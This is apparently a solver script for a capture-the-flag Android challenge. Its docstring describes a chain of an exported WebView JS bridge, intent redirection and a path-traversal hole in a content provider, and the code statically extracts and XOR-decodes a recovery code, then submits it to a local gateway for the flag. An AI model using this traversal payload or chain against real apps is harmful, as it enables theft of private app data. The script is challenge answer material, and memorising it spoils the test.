#!/usr/bin/env python3
"""End-to-end solver for mobile-nimbus.

No emulator needed: the APK analysis reproduces the exploit chain statically.

  1. Manifest: exported ShareActivity, non-exported PickerActivity,
     VaultProvider (grantUriPermissions=true) at authority
     com.northwind.nimbus.vault.
  2. ShareActivity: loads `url` in a WebView that exposes JS bridge
     `nimbus.open(intentUri)` -> Intent.parseUri -> startActivity.
     PickerActivity: takes getIntent().getData() and fires an implicit
     ACTION_PICK with FLAG_GRANT_READ_URI_PERMISSION.
     VaultProvider: content://com.northwind.nimbus.vault/recovery.txt maps to
     files/vault/recovery.txt.
  3. VaultProvider naively does new File(filesDir/vault, path). Its guard only
     blocks a path that *starts* with "../", so a leading segment escapes it:
     content://com.northwind.nimbus.vault/notes/../../../shared_prefs/nimbus_prefs.xml
     The vault folder itself only holds a pointer (recovery.txt says the code
     moved to app preferences).
  4. Vault.recovery(): base64 blob (VaultData.BLOB) XOR'd with (0x23 + i*5)
     -> the recovery code.
  5. POST the recovery code to the gateway -> flag.
"""
import argparse
import base64
import glob
import json
import os
import re
import shutil
import struct
import subprocess
import sys
import urllib.request
import zipfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
DIST = os.path.join(ROOT, "dist")
APK = os.path.join(DIST, "nimbus.apk")


def find_aapt2():
    p = shutil.which("aapt2")
    if p:
        return p
    for c in sorted(glob.glob("/opt/android-sdk/build-tools/*/aapt2")):
        return c
    return None


def dump_manifest(apk):
    aapt2 = find_aapt2()
    if not aapt2:
        return None
    out = subprocess.run(
        [aapt2, "dump", "xmltree", "--file", "AndroidManifest.xml", apk],
        capture_output=True, text=True,
    )
    return out.stdout


def dex_strings(data: bytes):
    if data[:4] != b"dex\n":
        raise ValueError("not dex")
    count, table = struct.unpack_from("<II", data, 0x38)
    out = []
    for i in range(count):
        off = struct.unpack_from("<I", data, table + 4 * i)[0]
        p = off
        while data[p] & 0x80:          # skip uleb128 utf16 length
            p += 1
        p += 1
        end = data.index(b"\x00", p)
        out.append(data[p:end].decode("utf-8", "replace"))
    return out


def recovery_from_dex(apk):
    with zipfile.ZipFile(apk) as z:
        dex = z.read("classes.dex")
    for s in dex_strings(dex):
        if len(s) < 16 or len(s) % 4:
            continue
        try:
            raw = base64.b64decode(s + "=" * (-len(s) % 4))
        except Exception:
            continue
        if len(raw) != 24:
            continue
        dec = bytes(b ^ (0x23 + i * 5) for i, b in enumerate(raw))
        if re.fullmatch(rb"[0-9a-f]{24}", dec):
            return dec.decode()
    raise RuntimeError("recovery code not found")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--apk", default=APK)
    ap.add_argument("--url", default="http://127.0.0.1:8124")
    args = ap.parse_args()

    print("[*] apk:", args.apk)
    m = dump_manifest(args.apk)
    if m:
        for line in m.splitlines():
            if "exported" in line or "authorities" in line or "grantUriPermissions" in line \
                    or "ShareActivity" in line or "PickerActivity" in line or "VaultProvider" in line:
                print("   ", line.strip())

    code = recovery_from_dex(args.apk)
    print("[*] traversal uri: content://com.northwind.nimbus.vault/notes/../../../shared_prefs/nimbus_prefs.xml")
    print("[*] recovery code:", code)

    req = urllib.request.Request(
        args.url.rstrip("/") + "/unseal",
        data=json.dumps({"recovery": code}).encode(),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=20) as r:
        body = json.loads(r.read().decode())
    flag = body.get("flag", "")
    print("[*] gateway says:", body)
    if not re.fullmatch(r"rectf26\{[^}]+\}", flag):
        sys.exit("[!] no flag returned")
    print(flag)
    print("[+] OK")


if __name__ == "__main__":
    main()
